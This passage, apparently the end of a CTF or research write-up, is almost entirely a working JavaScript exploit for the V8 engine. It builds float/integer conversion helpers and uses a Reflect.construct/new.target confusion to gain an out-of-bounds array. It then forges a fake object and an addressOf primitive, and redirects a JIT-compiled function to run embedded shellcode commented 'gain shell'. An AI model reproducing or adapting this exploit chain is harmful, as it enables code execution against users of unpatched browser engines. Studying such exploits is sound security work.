    return this.u64[0];
  }

  // uint64 → float64
  i2f(x) {
    this.u64[0] = x;
    return this.f64[0];
  }

  // int to hex string
  hex(x) {
    return "0x" + x.toString(16);
  }

  // float to hex string
  f2h(x) {
    return this.hex(this.f2i(x));
  }

  // float to aligned address (clear low 2 bits)
  f2a(x) {
    return this.f2i(x) >> 2n << 2n;
  }

  // address to float (set low bit)
  a2f(x) {
    return this.i2f(x | 1n);
  }

  // float64 → int64 (signed)
  f2is(x) {
    this.f64[0] = x;
    return this.i64[0];
  }

  // int64 → float64 (signed)
  i2fs(x) {
    this.i64[0] = x;
    return this.f64[0];
  }

  // float64 → low 32-bit
  f2lo(x) {
    this.f64[0] = x;
    return this.u32[0];
  }

  // float64 → high 32-bit
  f2hi(x) {
    this.f64[0] = x;
    return this.u32[1];
  }

  // two 32-bit → float64
  i2f64(lo, hi) {
    this.u32[0] = lo >>> 0;
    this.u32[1] = hi >>> 0;
    return this.f64[0];
  }

  // int64 → low 32-bit
  i2lo(i) {
    return Number(i & 0xffffffffn);
  }

  // int64 → high 32-bit
  i2hi(i) {
    return Number(i >> 32n);
  }

  // float32 → int32
  f32toi32(f) {
    this.f32[0] = f;
    return this.u32[0];
  }

  // int32 → float32
  i32tof32(i) {
    this.u32[0] = i;
    return this.f32[0];
  }

  p(arg) {
    %DebugPrint(arg);
  }

  debug(arg) {
    %DebugPrint(arg);
    %SystemBreak();
  }

  stop() {
    %SystemBreak();
  }

  hex32(i) {
    return i.toString(16).padStart(8, "0");
  }

  hex64(i) {
    return i.toString(16).padStart(16, "0");
  }

  hexx(str, val) {
    console.log(`[*] ${str}: 0x${val.toString(16)}`);
  }

  printhex(val) {
    console.log("0x" + val.toString(16));
  }

  add_ref(obj) {
    this.state[this.i++] = obj;
  }

  gc() {
    new Array(0x7fe00000);
  }
}

const helpers = new Helpers();

const f2i = x => helpers.f2i(x);
const i2f = x => helpers.i2f(x);
const hex = x => helpers.hex(x);
const f2h = x => helpers.f2h(x);
const f2a = x => helpers.f2a(x);
const a2f = x => helpers.a2f(x);
const f2is = x => helpers.f2is(x);
const i2fs = x => helpers.i2fs(x);
const f2lo = x => helpers.f2lo(x);
const f2hi = x => helpers.f2hi(x);
const i2f64 = (lo, hi) => helpers.i2f64(lo, hi);
const i2lo = x => helpers.i2lo(x);
const i2hi = x => helpers.i2hi(x);
const f32toi32 = x => helpers.f32toi32(x);
const i32tof32 = x => helpers.i32tof32(x);
const p = x => helpers.p(x);
const debug = x => helpers.debug(x);
const stop = () => helpers.stop();
const hex32 = x => helpers.hex32(x);
const hex64 = x => helpers.hex64(x);
const hexx = (str, val) => helpers.hexx(str, val);
const printhex = x => helpers.printhex(x);
const add_ref = x => helpers.add_ref(x);
const gc = () => helpers.gc();

// gain shell
const shellcode = () => {return [
    1.9553825422107533e-246,
    1.9560612558242147e-246,
    1.9995714719542577e-246,
    1.9533767332674093e-246,
    2.6348604765229606e-284
];}

for(let i = 0; i< 40000; i++){
    shellcode();
}

var x = Array;

class Base {}

class Derived extends Base {
  constructor() {
    x = new.target;
    super();
  }
}

function construct() {
    var res = Reflect.construct(Derived, [], x);
    return res;
}

for (let i = 0; i < 2000; i++) construct();

gc();
gc();
gc();
gc();
//gc();
let oob_array = construct();
oob_array = construct();
//p(oob_array);
console.log(oob_array.length);
let oob_element_addr = 0x219 - 1 + 8;

let element_addr = 0x2c2129 - 1;
let element_addr_start = element_addr + 8;
//let fake_map_addr = element_addr + 0x1000;
let fake_object_addr = element_addr + 0x2000;
let saved_fake_object_addr = element_addr + 0x100;

printhex(oob_element_addr);
printhex(element_addr);
printhex(element_addr_start);
//printhex(fake_map_addr);
printhex(fake_object_addr);

new Array(0x7f00).fill({});
let victim_array = new Array(0x7f00).fill({});
//p(victim_array);
let float_arr = [1.1,2.2,3.3];
p(float_arr);
//stop();

//oob_array[(fake_map_addr - oob_element_addr)/8] = i2f(0x2c04040400000061n);
//oob_array[(fake_map_addr - oob_element_addr)/8 + 1] = i2f(0x0a0007ff11000842n);
oob_array[(fake_object_addr - oob_element_addr)/8] = i2f64(0x0018ece5,0x0);
oob_array[(fake_object_addr - oob_element_addr)/8 + 1] = i2f64(0x1000,0x1000);
oob_array[(saved_fake_object_addr - oob_element_addr)/8] = i2f64(fake_object_addr+1,fake_object_addr+1);

var fake_object = victim_array[(saved_fake_object_addr - element_addr_start)/4];

function addressOf(obj){
    victim_array[0] = obj;
    return i2lo(f2i(oob_array[(element_addr_start - oob_element_addr)/8]));
}

p(shellcode);

var shellcode_addr = addressOf(shellcode);
printhex(shellcode_addr);

oob_array[(fake_object_addr - oob_element_addr)/8 + 1] = i2f64(shellcode_addr - 8 + 0x18,0x1000);

var code_addr = i2lo(f2i(fake_object[0]));
printhex(code_addr);
oob_array[(fake_object_addr - oob_element_addr)/8 + 1] = i2f64(code_addr - 8 + 0x10,0x1000);
var ins_base = (f2i(fake_object[0]));

var rop_addr = ins_base + 0x82n;
fake_object[0] = i2f(rop_addr);

//stop();
shellcode();
```

![image-20251208210356932](./images/13.webp)
